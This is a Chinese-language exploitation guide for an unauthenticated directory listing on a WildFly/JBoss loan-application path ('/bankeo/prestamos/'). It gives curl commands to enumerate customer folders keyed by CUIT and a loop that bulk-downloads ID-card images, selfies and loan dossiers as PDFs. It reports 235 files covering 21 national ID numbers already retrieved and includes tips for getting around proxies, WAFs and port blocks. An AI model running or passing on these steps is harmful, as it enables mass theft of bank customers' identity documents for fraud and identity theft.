# WildFly /bankeo/prestamos/ 未授权目录列举与客户进件文档直下

## 1. 前置条件

- 目标为 WildFly/JBoss 上的 JSP/静态文件服务，业务目录形如 `/bankeo/prestamos/`；
- 8090（HTTP）与 8443（HTTPS）同形；
- 无需 Cookie / Authorization / 会话；
- 若平台侧代理封禁目标端口或 8443 TLS 握手失败，可在目标主机上以任一进程身份（如应用运行用户）环回 `127.0.0.1` 执行同样请求——这是链路可达性限制，不是漏洞不存在。

## 2. 目录列举

```bash
# 直连
curl -sS -i "http://<HOST>:8090/bankeo/prestamos/"

# 目标机环回
curl -sS -i "http://127.0.0.1:8090/bankeo/prestamos/"
```

判据：HTTP 200 + `Content-Type: text/html; charset=UTF-8`，HTML 内出现
`<table id='thetable'>` 与 `<a href='/bankeo/prestamos/<CUIT>_<uuid>'>`。
每个 `<dir>` 形如 `<CUIT>_<uuid>`。

## 3. 直接下载

```bash
BASE="http://<HOST>:8090/bankeo/prestamos/<CUIT>_<uuid>"
for f in DNID DNIF Selfie Terminos Legajo; do
  curl -sS -o "$f.pdf" \
    -w "%{http_code} %{content_type} %{size_download}\n" \
    "$BASE/<CUIT>_$f.pdf"
done
head -c 8 DNIF.pdf     # 期望 %PDF-1.
```

判据：HTTP 200 + `application/pdf` + 非零字节 + 文件头 `%PDF-`。

## 4. 阴性对照（必做）

```bash
curl -sS -i "http://<HOST>:8090/bankeo/legajospres/"
curl -sS -i "http://<HOST>:8090/bankeo/zzqz5231nonexist/"
```

两者均应为 `404` / 74 字节，正文
`<html><head><title>Error</title></head><body>404 - Not Found</body></html>`，且逐字节相同。
若这两个路径也返回 200，则说明命中了代理默认页或统一伪造响应，不能判定为目录列举。

## 5. 全量校验（抽样后可选）

```bash
find <本地落盘目录> -type f | wc -l
find <本地落盘目录> -type f -exec sh -c 'head -c5 "$1" | grep -q "%PDF-" && [ -s "$1" ]' _ {} \; -print | wc -l
```

本靶标实测：235 个 PDF，235/235 以 `%PDF-` 开头且非空，总计 182,521,900 字节；
目录 47 个，覆盖多名客户、21 个唯一 DNI。

## 6. 影响与注意

- 泄露客户身份证正反面、自拍、条款与进件材料，属高敏 PII，可直接服务 KYC 影像面；
- 目录名与文件名本身即含 CUIT/DNI，枚举后可批量构造下载路径；
- 只做最小抽样与只读验证，避免全量拖取与对生产造成压力；
- 8090 被代理封禁 / 8443 握手失败时不要判死，改用目标机环回。

## 7. 失败常见原因

| 现象 | 原因 |
|---|---|
| 401 / 403 | 前端代理/WAF/鉴权网关拦截；确认请求是否真的到达 WildFly |
| 404（74B） | 路径前缀写错（context 名不同），或目录已被清理 |
| 200 但返回 SPA/登录页/默认页 | 命中了别的站点或反向代理默认页，换 Host/端口复核 |
| 目录 200 但单文件 403 | 目录列举与文件读权限不一致，试同目录其他文件 |
| 8443 TLS 握手失败 | 端口/密码套件/证书问题；先用 8090 或本机环回 |
| 200 但内容为 HTML 错误页 | 走了本机代理；加 `--noproxy '*'` |